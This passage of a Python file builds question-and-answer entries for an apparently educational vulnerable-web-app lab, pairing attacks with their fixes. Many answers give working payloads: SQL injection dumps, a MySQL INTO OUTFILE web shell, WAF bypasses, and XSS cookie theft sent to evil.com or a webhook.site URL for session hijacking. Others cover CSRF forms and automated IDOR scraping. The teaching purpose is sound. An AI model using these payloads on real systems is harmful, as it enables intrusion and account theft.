    "The secure version has an isAdmin middleware that runs before the admin route handler: if (!req.session.userId || req.session.role !== 'admin') return res.status(403) The check is server-side — the role is read from the session, which is stored on the server, not the browser. There is no way to fake a server-side session value from the browser. You must be logged in as an account with role='admin' in the database."),
  q("Login Page","Why is the login on the secure version slower?",
    "The secure version uses bcrypt to verify passwords, which deliberately takes about 100ms. This is intentional — it makes brute force attacks impractical. On top of that, express-rate-limit allows only 5 login attempts per 15 minutes. Combining a slow hash function with rate limiting makes offline and online brute force attacks effectively impossible within any reasonable timeframe."),
  q("Dashboard","What does the secure version do differently with sessions?",
    "The secure version: uses a session secret from the environment variable (not hardcoded), regenerates the session ID on login (prevents session fixation), sets HttpOnly (XSS cannot steal the cookie), sets Secure in production (only sent over HTTPS), sets SameSite=strict (prevents CSRF), sets maxAge of 1 hour (idle sessions expire). The vulnerable version fails every one of these checks."),
  q("Register Page","Why are passwords shown as hash strings in the secure version database?",
    "The secure version uses bcrypt.hash(password, 12) before storing. The output looks like: $2b$12$X9hJ2kL3mN4pQ5rS6tU7vO... — this is the bcrypt hash containing the algorithm ($2b$), cost factor (12), salt, and hash all in one string. It cannot be reversed. When you log in, bcrypt.compare(enteredPassword, storedHash) re-hashes your entry and compares — without ever decrypting the stored hash."),
]


#PATH TRAVERSAL
PATH_TRAVERSAL_ENTRIES = [
  q("File Gallery","What is path traversal?",
    "Path traversal is an attack where the attacker uses ../ sequences in a filename or URL parameter to navigate outside the intended directory. For example: /download?file=../../etc/passwd would try to read the system password file instead of a file in the uploads folder. The goal is to read files the application never intended to expose — configuration files, private keys, database files, system files."),
  q("File Gallery","How do I test for path traversal in the file download feature?",
    "Step 1: Find a URL that reads a file, like /gallery/download?file=myfile.pdf. Step 2: Try: /gallery/download?file=../../etc/passwd Step 3: Try URL-encoded versions: /gallery/download?file=..%2F..%2Fetc%2Fpasswd Step 4: Try double encoding: ..%252F..%252Fetc%252Fpasswd Step 5: If the server returns the content of /etc/passwd or a different file outside uploads, path traversal is confirmed."),
  q("File Upload","How does path traversal in filenames work?",
    "If an app uses the original filename to save an uploaded file without sanitizing it, you can upload a file named: ../../server.js or ../config.php. If the server's upload directory is /var/www/uploads/ this would save the file to /var/www/server.js, overwriting your application's main file with your content. This could inject backdoor code directly into the application."),
  q("File Gallery","How does the secure version prevent path traversal?",
    "The secure version uses UUID filenames instead of original names, making traversal sequences impossible. All file operations use path.basename() to strip any directory components. The upload path is constructed using path.join(uploadDir, safeFilename) which normalizes the path. Additionally, input validation rejects filenames containing ../, /, or \\ before processing."),
]


#INFORMATION DISCLOSURE
INFO_DISC = [
  q("Dashboard","What is information disclosure?",
    "Information disclosure is when an application accidentally reveals information that helps an attacker. Examples in this app: the error page shows the full stack trace including file paths and library versions, the verbose error messages reveal whether a username exists (Username not found vs Wrong password), HTTP headers reveal the server is running Node.js/Express. Each piece of information helps an attacker build a more targeted attack."),
  q("Login Page","How does a login error message help attackers?",
    "If the login page says 'Username not found' for wrong usernames and 'Wrong password' for correct usernames with wrong passwords, an attacker can use this to enumerate valid usernames. Step 1: Try many usernames until 'Username not found' changes to 'Wrong password'. Step 2: Now the attacker knows the correct username and can focus brute force just on the password. A secure app always says 'Invalid username or password' regardless of which is wrong."),
  q("Dashboard","What information does a stack trace expose?",
    "A stack trace reveals: the full file path of every file in the call stack (showing the server's directory structure), the versions of libraries being used (helping identify known vulnerabilities in those versions), internal variable names and logic flow (helping understand how to bypass checks), and the database driver and query structure. The vulnerable app shows full stack traces on errors. The secure app returns a generic message."),
  q("Dashboard","What are HTTP response headers that reveal server information?",
    "The X-Powered-By: Express header reveals the framework. Server: Apache/2.4.52 reveals the web server and version. These headers help attackers look up known vulnerabilities for that specific version. Helmet removes X-Powered-By automatically. You can also set app.disable('x-powered-by') in Express directly. Removing version information is not a complete fix but it raises the cost of automated scanning."),
]


#CVSS DASHBOARD
CVSS_ENTRIES = [
  q("Dashboard","What is the CVSS exploit dashboard in this app?",
    "The CVSS dashboard is built into the vulnerable application. It monitors your actions and detects when you successfully trigger a vulnerability. For example: when you use SQL injection on the login page, enter an XSS payload in a post, or upload a dangerous file, the dashboard records the exploit, assigns it a CVSS score, and shows it in the floating badge. It turns the lab into a game where you collect vulnerability exploits and see their real-world severity."),
  q("Dashboard","How do I view the CVSS exploit dashboard?",
    "The floating badge in the corner of every page shows how many exploits you have triggered this session. Click the badge to open the full dashboard, which shows: the name of each exploit triggered, the CVSS score and severity level (Critical/High/Medium/Low), when it was triggered, and a brief explanation of why it is rated that way. Use it to track your progress through the lab exercises."),
  q("Dashboard","What CVSS score does SQL injection get in this app?",
    "SQL injection on the login page is rated CVSS 9.8 Critical. The score breaks down as: Attack Vector: Network (reachable remotely), Attack Complexity: Low (easy to exploit), Privileges Required: None (no login needed), User Interaction: None (no victim action required), Confidentiality Impact: High (reads all data), Integrity Impact: High (can modify data), Availability Impact: High (can delete data). Scoring high on all three CIA pillars with no requirements gives the maximum score."),
  q("Dashboard","What CVSS score does stored XSS get?",
    "Stored XSS is typically rated CVSS 8.8 High (or up to 9.8 if combined with session hijacking). It requires network access, low complexity, but does need user interaction (a victim must view the page). It has high impact on confidentiality (steals sessions), integrity (performs actions as user), and availability (can delete content). The reduced score from Critical to High is mainly because a victim must view the page."),
  q("Dashboard","Why is plaintext password storage a Critical vulnerability?",
    "Plaintext password storage is rated CVSS 9.8 Critical because: when the database is accessed via SQL injection (also Critical), every password is immediately readable with zero effort. Passwords cannot be 'unread.' Victims cannot change what damage has been done. Most people reuse passwords, so exposure here means breach of Gmail, banking, and other services too. The combination of easy database access (SQL injection) and plaintext storage is catastrophic."),
]


#REGISTER PAGE
REGISTER_ENTRIES = [
  q("Register Page","What vulnerabilities exist on the registration page?",
    "The vulnerable registration page has: no input validation (you can register with an empty username or a 1-character password), no duplicate username check that prevents timing attacks, verbose error messages that reveal if a username already exists, no CSRF token on the form, and stores the password in plaintext. An attacker can enumerate all existing usernames by trying to register them and seeing if they get 'username taken'."),
  q("Register Page","How can I enumerate usernames via the registration page?",
    "Step 1: Try to register with username 'admin'. Step 2: If the page says 'Username already taken', you have confirmed admin exists. Step 3: Try 'raul', 'alice', 'john', etc. Step 4: Build a list of confirmed usernames. Step 5: Use this list to focus brute force attacks. This is username enumeration via registration. The fix is to use a generic message: 'Registration failed, please try different details.'"),
  q("Register Page","What input validation should the registration form have?",
    "Minimum requirements: username 3-20 characters, letters and numbers only, no special characters that could cause injection. Password: minimum 8 characters, at least one uppercase, one lowercase, one number, one symbol. Email: valid email format. All fields required. Maximum length limits to prevent buffer overflow-style attacks. The secure version uses express-validator to enforce all of these before the data ever reaches the database."),
  q("Register Page","What is mass assignment vulnerability?",
    "Mass assignment is when an app automatically fills object properties from user-supplied data without filtering. If the user table has a 'role' column and the registration code does INSERT INTO users VALUES (req.body), an attacker could add role=admin to their registration request. Suddenly they are an admin. The fix is an explicit allowlist: only extract username, email, and password from req.body, never other fields."),
]


#ADDITIONAL ADVANCED / EDGE CASE ENTRIES
ADVANCED_ENTRIES = [
  q("Dashboard","What is Server-Side Request Forgery (SSRF)?",
    "SSRF is when an attacker tricks the server into making HTTP requests to internal resources. For example: if a feature fetches a URL you provide, you could give it http://localhost:8080/admin or http://169.254.169.254/metadata (AWS metadata endpoint). The server makes the request from its own network, bypassing firewalls that block direct access. SSRF is OWASP A10. This app does not have SSRF but it is important to understand as a concept."),
  q("Dashboard","What is Cross-Origin Resource Sharing (CORS)?",
    "CORS is a browser mechanism that controls which websites can read responses from your API. A misconfigured CORS policy like Access-Control-Allow-Origin: * (allows any site) means any malicious website can make requests to your API using a victim's cookies and read the response. The attacker's site reads private user data as if it were the user. CORS misconfigurations are common in APIs and single-page applications."),
  q("Dashboard","What is insecure deserialization?",
    "Deserialization converts stored data back into an object. If the app deserializes user-supplied data without validation, an attacker can craft malicious serialized objects that execute code when deserialized. This can lead to Remote Code Execution. Java, PHP, Python pickle, and Node.js are common targets. OWASP A08. Mitigation: never deserialize untrusted data, use allowlists, and prefer JSON over binary serialization formats."),
  q("Dashboard","What is a second-order SQL injection?",
    "Second-order injection is when malicious data is stored safely but then used unsafely later. For example: you register with username admin'-- which is stored correctly (escaped on insert). But later, the app retrieves your username and uses it in another query without escaping. The stored apostrophe causes injection in the second query. Second-order injection is harder to find because the input and the vulnerability are in different parts of the application."),
  q("Dashboard","What is clickjacking and how do I demonstrate it?",
    "Clickjacking puts your app in a transparent iframe over a malicious page. Step 1: Create an HTML page with: <iframe src='http://localhost:3001' style='opacity:0; position:absolute; width:100%; height:100%;'></iframe> Step 2: Add a button underneath the iframe that appears where the delete account button would be. Step 3: The victim sees the harmless button but clicks the delete account button in the invisible iframe. X-Frame-Options: DENY prevents the app from being iframed at all."),
  q("Dashboard","What is HTTP request smuggling?",
    "Request smuggling exploits differences in how front-end and back-end servers parse HTTP requests, specifically around Content-Length and Transfer-Encoding headers. By crafting an ambiguous request, an attacker can 'smuggle' a second hidden request that poisons the connection for other users. This can lead to cache poisoning, session hijacking, and bypassing security controls. It is an advanced attack requiring a proxied architecture."),
  q("Search Page","What is LDAP injection?",
    "LDAP injection is similar to SQL injection but targets LDAP directories instead of databases. LDAP is used for authentication in enterprise environments. If a login form queries an LDAP directory without sanitizing input, a payload like *)(uid=*))(|(uid=* can bypass authentication. The fix is the same as SQL injection: use parameterized queries or escape special LDAP characters: ( ) * \\ / NUL."),
  q("Dashboard","What is XML External Entity (XXE) injection?",
    "XXE is when an application parses XML that contains a reference to an external entity. An attacker defines an entity that reads a file: <!ENTITY xxe SYSTEM 'file:///etc/passwd'>. When the XML is parsed, the server reads /etc/passwd and returns it in the response. XXE can also be used for SSRF. The fix is to disable external entity processing in the XML parser configuration."),
  q("Dashboard","What is a timing attack?",
    "A timing attack exploits differences in response time to infer secret information. For example: if a login check returns faster for wrong usernames than wrong passwords, you can determine which username is correct by measuring response times. bcrypt.compare() is timing-safe by design. The vulnerable app's direct string comparison (password === storedPassword) is slightly faster for short mismatches, enabling timing attacks on passwords."),
  q("Dashboard","What is sub-resource integrity (SRI)?",
    "SRI is a security feature that lets browsers verify that external resources (CDN scripts, stylesheets) have not been tampered with. You add a hash: <script src='cdn.com/jquery.min.js' integrity='sha384-...' crossorigin='anonymous'>. If the CDN is compromised and the file changes, the hash no longer matches and the browser refuses to load it. This protects against supply chain attacks where CDN content is modified."),
  q("Dashboard","What is open redirect?",
    "Open redirect is when an application uses a user-controlled URL parameter to redirect after login: /login?next=http://evil.com. After successful login the app redirects to evil.com, which the user trusts because they came from a real login flow. This enables phishing — the victim is sent to a fake site after a real login. The fix is to only allow redirects to relative URLs (starting with /) and never to absolute external URLs."),
  q("Dashboard","What is directory listing?",
    "Directory listing is when a web server shows the contents of a directory as an HTML file list when there is no index file. An attacker can browse to /uploads/ and see every uploaded file. This is an information disclosure vulnerability that lets attackers download files they should not be able to see. It is caused by server misconfiguration. Fix: disable directory listing in the server config and serve files only through application routes."),
  q("Dashboard","What is vertical vs horizontal scaling and how does it affect session security?",
    "Horizontal scaling means running multiple server instances behind a load balancer. In-memory sessions do not scale horizontally — if user A logs in to server 1 but their next request goes to server 2, server 2 has no session for them. The fix is a shared session store like Redis. This is not a vulnerability but an architectural issue that can cause security problems if sticky sessions are misconfigured, allowing session data to leak between servers."),
  q("Dashboard","What is the principle of defense in depth?",
    "Defense in depth means layering multiple independent security controls so that if one fails, others catch the attack. For XSS: sanitize input (layer 1) AND set CSP header (layer 2). For SQL injection: parameterized queries (layer 1) AND a WAF (layer 2). For passwords: bcrypt hashing (layer 1) AND rate limiting (layer 2). No single control is perfect. Multiple independent layers dramatically reduce overall risk."),
  q("Dashboard","What is a WAF (Web Application Firewall)?",
    "A WAF inspects HTTP traffic and blocks requests that match known attack patterns. It sits in front of the application and filters SQL injection strings, XSS payloads, and other malicious content before they reach the app. Common WAFs: Cloudflare WAF, ModSecurity, AWS WAF. WAFs are not a replacement for fixing vulnerabilities in code — they are an additional layer. Attackers often bypass WAFs with encoding tricks; fixing the root cause is always better."),
  q("Dashboard","What is threat modelling?",
    "Threat modelling is a structured process to identify security risks before writing code. The STRIDE model asks: Spoofing (can someone pretend to be you?), Tampering (can data be modified?), Repudiation (can someone deny an action?), Information Disclosure (can data be read by the wrong people?), Denial of Service (can the service be made unavailable?), Elevation of Privilege (can someone gain more access?). This app demonstrates attacks in every STRIDE category."),
  q("Login Page","What is multi-factor authentication (MFA)?",
    "MFA requires two or more proofs of identity: something you know (password), something you have (phone/authenticator app), something you are (fingerprint). Even if an attacker steals a password via SQL injection, they cannot log in without the second factor. MFA defeats credential stuffing, brute force, and phishing attacks. This app does not implement MFA but it is considered a best practice for any production application with sensitive data."),
  q("Dashboard","What is a penetration test report?",
    "A pentest report documents findings from a security test. It includes: an executive summary for non-technical management, methodology used, scope (what was tested), findings listed by severity, for each finding: CVSS score, description, steps to reproduce, evidence (screenshots), remediation recommendation. The report lets the development team prioritize and fix vulnerabilities. Your lab journal tracking exploits on this app is a simplified pentest report."),
  q("Dashboard","What is input validation vs output encoding?",
    "Input validation checks that data is in the expected format before accepting it — reject anything unexpected. Output encoding converts special characters to safe representations when displaying data — < becomes &lt; so it is displayed but not executed. Input validation prevents bad data from entering the system. Output encoding prevents whatever does get in from being executed. Both are needed: validate on input, encode on output."),
  q("Dashboard","What is the Same-Origin Policy (SOP)?",
    "The Same-Origin Policy is a browser security rule that prevents a script from one origin (e.g. evil.com) from reading data from another origin (e.g. bank.com). Two URLs have the same origin if they share protocol, domain, and port. SOP is why XSS is so dangerous — an injected script runs in the victim's origin, bypassing SOP, and can read all cookies, localStorage, and make requests as the victim."),
  q("Dashboard","What is a Content Security Policy nonce?",
    "A CSP nonce is a random value added to the CSP header and to legitimate script tags: Content-Security-Policy: script-src 'nonce-abc123'. Only scripts with the matching nonce execute. This allows specific inline scripts while blocking all others including injected XSS payloads (which do not know the nonce). The nonce must be random and unique per page load. It is the most flexible way to use CSP without breaking existing inline scripts."),
  q("Dashboard","What is prototype pollution?",
    "Prototype pollution is a JavaScript vulnerability where an attacker modifies Object.prototype, affecting all objects in the application. Example payload in a JSON parameter: {'__proto__':{'isAdmin':true}}. If the app merges this JSON into an object, isAdmin becomes true for every object in the runtime. This can bypass authorization checks or cause unexpected application behaviour. Mitigation: never use user input as keys in recursive object merges."),
  q("User Profile","What is user enumeration and why is it a risk?",
    "User enumeration means an attacker can determine which usernames exist on a system. It happens when error messages differ: 'Username not found' vs 'Wrong password'. With a valid username list, brute force and credential stuffing attacks become much more efficient — the attacker only needs to crack existing accounts. Fix: use the same generic message for all auth failures: 'Invalid username or password.'"),
  q("Dashboard","What is a zero-day vulnerability?",
    "A zero-day is a vulnerability that is not yet publicly known or patched. The name comes from developers having zero days to fix it before attackers can exploit it. Zero-days are extremely valuable because no existing patches exist. They are used by nation-state attackers and sold on underground markets for high prices. The vulnerabilities in this educational app are known and intentional, not zero-days."),
  q("Dashboard","What is the difference between authentication and authorization?",
    "Authentication is verifying who you are — proving your identity with a username and password. Authorization is checking what you are allowed to do — verifying your permissions for a specific action. SQL injection bypasses authentication. IDOR bypasses authorization. Both are equally important. The vulnerable app has weak authentication (SQL injectable) and broken authorization (no ownership checks). The secure version fixes both."),
]


#TOOL WORKFLOW & METHODOLOGY
WORKFLOW_ENTRIES = [
  q("Dashboard","What is the recommended order to test this application?",
    "Recommended testing workflow: 1) OWASP ZAP automated scan (30 min) — get a full picture of all vulnerabilities quickly. 2) Burp Suite manual testing (1-2 hours) — exploit SQL injection, XSS, and IDOR manually to understand how they work. 3) SQLMap deep SQL injection (30 min) — demonstrate full database extraction. 4) Repeat on the secure version — see every attack blocked. This order goes from automated overview to deep manual understanding."),
  q("Dashboard","What should I do before starting any security test?",
    "Before testing: 1) Get written permission — only test systems you own or have explicit permission to test. 2) Understand the scope — what is in scope and out of scope. 3) Start a lab session from the homepage to get your own isolated container. 4) Note down the target URL (your session URL). 5) Open Burp Suite and configure your browser proxy. 6) Open OWASP ZAP. 7) Have a notes document ready to record findings. Never test on shared infrastructure."),
  q("Dashboard","What information should I record for each vulnerability I find?",
    "For each finding record: vulnerability name and type (e.g. SQL injection — authentication bypass), affected URL and parameter, steps to reproduce, the exact payload used, a screenshot or copy of the response confirming the exploit, CVSS score and severity, and the remediation. This is the format a professional pentest report uses. Your CVSS dashboard records findings automatically but add your own notes for the full picture."),
  q("Dashboard","What is recon and why does it come first in pentesting?",
    "Reconnaissance (recon) is gathering information about the target before attacking. Active recon: directory enumeration (finding hidden paths), port scanning, service version detection. Passive recon: reading the app's HTML source, checking for comments with credentials, reading error messages. ZAP's spider does automated recon. The goal is to understand the attack surface before choosing which vulnerabilities to test. Knowing what you are attacking makes everything more efficient."),
  q("Dashboard","How do I use Burp Suite to map all application endpoints?",
    "Step 1: Enable Burp Proxy. Step 2: Browse every page of the app while logged in — click every link, submit every form. Step 3: In Burp, go to Target > Site Map. Step 4: You see every URL Burp captured organized in a tree. Step 5: Right-click the target and choose 'Actively scan this host' (Pro) or manually inspect each endpoint. The Site Map gives you a complete inventory of the attack surface."),
]


#CWE / CVSS CLARIFICATIONS - explicit entries so the model learns correct numbers
CWE_ENTRIES = [
  q("Dashboard","What is the CWE number for SQL injection?",
    "SQL injection is CWE-89 (Improper Neutralization of Special Elements used in an SQL Command). It has a CVSS score of 9.8 Critical. Do not confuse it with CWE-79 (XSS) or CWE-639 (IDOR). CWE-89 specifically covers attacks where user input is concatenated into SQL queries without parameterization."),
  q("Dashboard","What is the CWE number for XSS?",
    "Cross-Site Scripting (XSS) is CWE-79 (Improper Neutralization of Input During Web Page Generation). Stored XSS has a CVSS score around 8.8 High. Reflected XSS is slightly lower. Do not confuse it with CWE-89 (SQL injection) or CWE-352 (CSRF). CWE-79 covers attacks where user input is rendered in the browser without sanitization, allowing script execution."),
  q("Dashboard","What is the CWE number for CSRF?",
    "Cross-Site Request Forgery is CWE-352 (Cross-Site Request Forgery). It typically scores around CVSS 8.1 High. Do not confuse it with CWE-639 (IDOR) or CWE-79 (XSS). CSRF — CWE-352 — is when a malicious site tricks a logged-in user's browser into making unintended requests to another site the user is authenticated on."),
  q("Dashboard","What is the CWE number for IDOR?",
    "Insecure Direct Object Reference (IDOR) is CWE-639 (Authorization Bypass Through User-Controlled Key) under the broader Broken Access Control category. CVSS score is typically around 7.5 High. Do not confuse CWE-639 with CWE-352 (CSRF) or CWE-89 (SQL injection). IDOR — CWE-639 — occurs when the application uses user-supplied IDs to access resources without verifying ownership."),
  q("Dashboard","What is the CWE number for unrestricted file upload?",
    "Unrestricted file upload is CWE-434 (Unrestricted Upload of File with Dangerous Type). It has a CVSS score up to 9.8 Critical because it can lead to Remote Code Execution. Do not confuse it with CWE-89 or CWE-79. CWE-434 specifically covers applications that accept uploaded files without validating the file type, extension, or content."),
  q("Dashboard","What are the CWE numbers for the main vulnerabilities in this app?",
    "The main vulnerabilities and their CWE numbers: SQL injection is CWE-89 (CVSS 9.8 Critical). XSS is CWE-79 (CVSS 8.8 High). CSRF is CWE-352 (CVSS 8.1 High). IDOR is CWE-639 (CVSS 7.5 High). Unrestricted file upload is CWE-434 (CVSS 9.8 Critical). Broken authentication (brute force, session fixation) is CWE-307 and CWE-384. Plaintext password storage is CWE-256. These numbers come from the MITRE CWE database."),
  q("Dashboard","What is the difference between CWE-352 and CWE-639?",
    "CWE-352 is CSRF (Cross-Site Request Forgery) — a malicious site tricks a logged-in user into making unintended requests. CWE-639 is IDOR (Insecure Direct Object Reference) — an authenticated user accesses resources they do not own by changing an ID. These are completely different attacks: CSRF forges requests from outside, IDOR exploits missing authorization checks from within. A common mistake is labelling CSRF as CWE-639 — CSRF is always CWE-352."),
  q("Dashboard","What is the CVSS score for session hijacking?",
    "Session hijacking via XSS typically inherits the XSS CVSS score of 8.8 High. If combined with a stored XSS vulnerability, the combined impact can reach Critical. The session theft itself — using a stolen cookie to impersonate a user — does not have its own separate CVSS score; it is the result of the underlying XSS or other vulnerability that enabled the cookie theft."),
  q("Login Page","How does session hijacking work step by step?",
    "Session hijacking steals a valid session cookie and uses it to impersonate the victim. Step 1: Attacker finds a way to steal the cookie — most commonly via stored XSS. Step 2: Attacker creates a malicious post with a cookie-stealing script. Step 3: Logged-in victim views the post; their session cookie is sent to the attacker's server. Step 4: Attacker opens their browser, goes to DevTools, Application, Cookies, and manually sets the stolen session cookie value. Step 5: Attacker refreshes the page and is now logged in as the victim — no password needed."),
  q("Edit Profile","What is the correct CWE for CSRF and how do you exploit it?",
    "CSRF is CWE-352. To exploit: Step 1: Log in to the app in one browser tab. Step 2: Visit a malicious page in another tab. Step 3: The malicious page has a hidden form that auto-submits to the app's edit profile endpoint. Step 4: Your browser automatically sends your session cookie with the forged request. Step 5: The app processes it because the cookie is valid. The fix is a CSRF token — a secret value tied to your session that the malicious page cannot know."),
]


#EXTRA ENTRIES - additional coverage for diversity
EXTRA = [
  #More SQL injection
  q("Login Page","What is in-band SQL injection?",
    "In-band injection means the result comes back through the same channel you sent the request. There are two subtypes: error-based (the error message contains data) and UNION-based (extra rows return your data). It is the easiest type to exploit because you can read the output directly in the browser response. The vulnerable app supports both because it shows database errors and renders query results directly."),
  q("Login Page","What is out-of-band SQL injection?",
    "Out-of-band injection sends data through a different channel, like DNS or HTTP requests from the database server. Example: the database calls LOAD_FILE or UTL_HTTP to contact an attacker-controlled server, embedding data in the request. It is used when the response never shows query output and time-based blind is too slow. It requires specific database features and outbound network access from the database server."),
  q("Search Page","How do I enumerate table names in SQLite using UNION injection?",
    "Step 1: Confirm column count with ORDER BY. Step 2: Use: ' UNION SELECT null,name,null FROM sqlite_master WHERE type='table'-- Step 3: The results show all table names: users, posts, comments, files, sessions. Step 4: Once you know the table name, enumerate columns: ' UNION SELECT null,sql,null FROM sqlite_master WHERE name='users'-- This shows the CREATE TABLE statement with every column name and type."),
  q("Search Page","How do I find column names using SQL injection?",
    "In SQLite: ' UNION SELECT null,sql,null FROM sqlite_master WHERE name='users'-- This returns the full CREATE TABLE statement showing every column. In MySQL: ' UNION SELECT null,column_name,null FROM information_schema.columns WHERE table_name='users'-- In both cases once you know the column names you can select exactly the data you want: ' UNION SELECT null,username,password FROM users--"),
  q("Login Page","What is the difference between SQL injection and NoSQL injection?",
    "SQL injection attacks relational databases (MySQL, PostgreSQL, SQLite) by injecting SQL syntax. NoSQL injection attacks document databases (MongoDB) by injecting query operators. MongoDB example: in the login field, send {username: {$gt: ''}, password: {$gt: ''}} — the $gt operator means 'greater than empty string' which matches every user. The fix in both cases is input validation and parameterized queries."),
  q("Dashboard","Can SQL injection be used to write files to the server?",
    "In some databases yes. MySQL on Linux with FILE privilege: SELECT '<?php system($_GET[\"cmd\"]); ?>' INTO OUTFILE '/var/www/html/shell.php'. This writes a web shell directly. SQLite does not support file writing. PostgreSQL has COPY TO FILE. This technique goes from SQL injection to Remote Code Execution in one step. It requires the database user to have FILE privilege and the web directory to be writable."),
  q("Login Page","What is a WAF bypass for SQL injection?",
    "Common WAF bypass techniques: 1) Encode the payload: URL encode or double-encode special chars. 2) Use comments to break keywords: SE/**/LECT or UN/**/ION. 3) Use alternative syntax: UNION ALL SELECT instead of UNION SELECT. 4) Change case: uNiOn SeLeCt. 5) Use hex encoding: 0x61646d696e instead of 'admin'. WAFs look for known patterns — slight variations often evade them. The real fix is parameterized queries, not WAF rules."),
  q("Admin Panel","How do I use SQL injection to change a user's password?",
    "If you have a SQL injection in a field that executes UPDATE or INSERT, you can modify data: '; UPDATE users SET password='hacked' WHERE username='admin'-- This requires stacked query support (not available in SQLite but works in MySQL). Alternatively, if you can dump the database, read admin's password hash, crack it, or use a UNION injection to read the reset token. The simplest path: use admin'-- to log in without knowing the password."),
  q("Search Page","What is a time-based blind SQL injection example?",
    "In SQLite: ' AND (SELECT CASE WHEN (1=1) THEN randomblob(100000000) ELSE 0 END)-- This causes a delay when the condition is true. In MySQL: ' AND SLEEP(5)-- causes a 5-second delay. To extract data: try each character of the password: ' AND (SELECT CASE WHEN substr(password,1,1)='a' THEN randomblob(100000000) ELSE 0 END FROM users WHERE username='admin')-- If it delays, the first character is 'a'. Repeat for each position."),
  q("Search Page","What SQLMap flags help with SQLite databases?",
    "SQLMap auto-detects SQLite. Useful flags: --dbms=sqlite forces detection. --technique=U tests UNION injection only (faster for SQLite). --string='result' helps SQLMap identify true vs false conditions. --dump-all dumps every table at once. --where='username=admin' adds a WHERE clause to the dump query. SQLite does not support stacked queries so --technique=S is skipped automatically."),

  #More XSS
  q("New Post","What is the JavaScript fetch API in an XSS payload?",
    "Using fetch in XSS: <script>fetch('https://evil.com/steal',{method:'POST',body:document.cookie})</script> This sends the victim's cookies in a POST body — harder to block than a URL parameter. The fetch API also allows reading the response, which GET-based payloads cannot do. This means XSS with fetch can do CSRF-like actions AND read the response: reading private messages, API keys stored in the page, etc."),
  q("View Post","What is XSS via SVG upload?",
    "SVG files are XML documents that can contain JavaScript: <svg xmlns='http://www.w3.org/2000/svg'><script>alert(1)</script></svg>. If the app lets you upload SVG files and serve them, visiting the SVG URL runs the script. Even if the app only allows image uploads, SVG is technically an image (image/svg+xml) but executes JavaScript. The fix: either block SVG uploads or serve them as Content-Disposition: attachment so they download instead of render."),
  q("New Post","What is mXSS (mutation XSS)?",
    "Mutation XSS happens when the browser's HTML parser mutates sanitized HTML in a way that reintroduces executable code. The sanitizer removes the script but the browser parser transforms the remaining HTML into something executable. For example: <noscript><p title='</noscript><img src=x onerror=alert(1)>'> Some sanitizers miss this because it looks safe until the browser parses it. DOMPurify has specific protections against known mXSS patterns."),
  q("Search Page","What is AngularJS XSS (template injection)?",
    "If an app uses AngularJS and puts user input inside an ng-app scope, Angular template syntax executes as code. Payload: {{7*7}} — if the page shows 49, template injection works. Real payload: {{constructor.constructor('alert(1)')()}} This executes JavaScript via Angular's expression evaluator. It is called a client-side template injection vulnerability and bypasses standard XSS filters that look for script tags."),
  q("New Post","How does XSS via HTML injection differ from script injection?",
    "HTML injection means you can insert HTML tags but not script execution — for example, inserting <b>bold</b> or <a href=...> You can use HTML injection for: phishing (add a fake login form), UI redressing (hide real content), or social engineering. It is less severe than XSS but still dangerous. Some apps strip script tags but allow other HTML. Try: <img src=x onerror=alert(1)> to escalate HTML injection to XSS."),
  q("Dashboard","What is stored XSS persistence and why is it serious?",
    "Stored XSS is persistent — the malicious code stays in the database until deleted. Every user who views the infected page triggers the attack automatically. This means: one successful injection affects all future visitors. An attacker does not need to be online when the attack happens. Deleting the attacker's account does not remove the payload — the post or comment must be deleted from the database. This persistence makes stored XSS one of the most impactful web vulnerabilities."),
  q("New Post","How do I use a webhook to capture XSS cookie data?",
    "Step 1: Go to webhook.site and copy your unique URL. Step 2: Create a post with: <script>document.location='https://webhook.site/YOUR_ID?c='+encodeURIComponent(document.cookie)</script> Step 3: When another user views the post, their browser is redirected to your webhook with the cookie in the URL. Step 4: Check webhook.site — you see the incoming request with the full cookie value. Step 5: Copy the cookie value and use it to hijack their session."),
  q("View Post","What does encodeURIComponent do in XSS payloads?",
    "encodeURIComponent() converts special characters like spaces, equals signs, and semicolons into percent-encoded values safe for URL parameters. Without it, the cookie string might break the URL if it contains & or = characters (common in cookies). Example: document.cookie might be 'session=abc123; path=/' — the semicolon and space would break a raw URL append. encodeURIComponent makes it: session%3Dabc123%3B%20path%3D%2F — a clean URL parameter."),

  #More CSRF
  q("Edit Profile","How do I test if a GET request is vulnerable to CSRF?",
    "Step 1: Find a state-changing GET endpoint like /admin/delete-user?id=5. Step 2: Create an HTML page with: <img src='https://target.com/admin/delete-user?id=5' style='display:none'> Step 3: When an admin visits your page, their browser loads the 'image' URL, sending their admin cookie. Step 4: The server processes the delete request. State-changing GET requests are especially dangerous — they are triggered by any HTML tag with a src attribute, not just forms."),
  q("Login Page","Why does logging out not help against CSRF?",
    "The CSRF attack already completed when the forged request was sent. Logging out does not undo the action — if your email was changed, it is already changed. The only protection is preventing the forged request from being accepted in the first place (CSRF tokens or SameSite cookies). This is why CSRF must be prevented architecturally, not after the fact."),
  q("Edit Profile","What is double submit cookie pattern for CSRF prevention?",
    "The double submit pattern works without server-side state. The server sets a CSRF cookie and also requires the same value as a hidden form field. When the form submits, the server compares the cookie value to the form field value. An attacker cannot read the cookie (SOP) so they cannot set the form field to match. This works even with stateless APIs but requires the cookie to be unguessable and HttpOnly=false (so JavaScript can read it)."),
  q("New Post","Can CSRF affect logged-out users?",
    "No. CSRF exploits the fact that the browser automatically sends session cookies with every request. If the user is not logged in, there is no session cookie to abuse. CSRF attacks require the victim to be authenticated. This is why CSRF tokens are only needed on authenticated endpoints. Login forms themselves do not need CSRF tokens because the user is not authenticated yet."),

  #More IDOR
  q("User Profile","What is mass IDOR exploitation?",
    "Mass IDOR exploitation uses automation to steal data from many IDs at once. Step 1: In Burp Intruder, set up a GET /profile/§1§ request. Step 2: Set payload to Numbers, range 1 to 1000. Step 3: Start attack. Step 4: Export all 200 OK responses. Step 5: Parse username, email, and other fields from each response. Result: complete user database in minutes without needing SQL injection. This is a real technique used in major data breaches."),
  q("Edit Post","What HTTP methods are affected by IDOR?",
    "IDOR can affect any HTTP method: GET /posts/5 reads another user's post. PUT /posts/5 edits it. DELETE /posts/5 deletes it. GET /api/user/5/messages reads private messages. POST /api/user/5/reset sends a password reset for user 5. Any endpoint that uses a user-controlled ID without verifying ownership is vulnerable. Many APIs are especially prone to IDOR because they return full objects by default."),
  q("Dashboard","What is the BOLA (Broken Object Level Authorization) term?",
    "BOLA is the API security world's term for IDOR. It stands for Broken Object Level Authorization. It appears as number 1 in the OWASP API Security Top 10 (separate from the web app Top 10). The concept is identical: an API endpoint accepts an object ID from the user and returns or modifies that object without checking whether the caller owns it. It is the most common API vulnerability."),
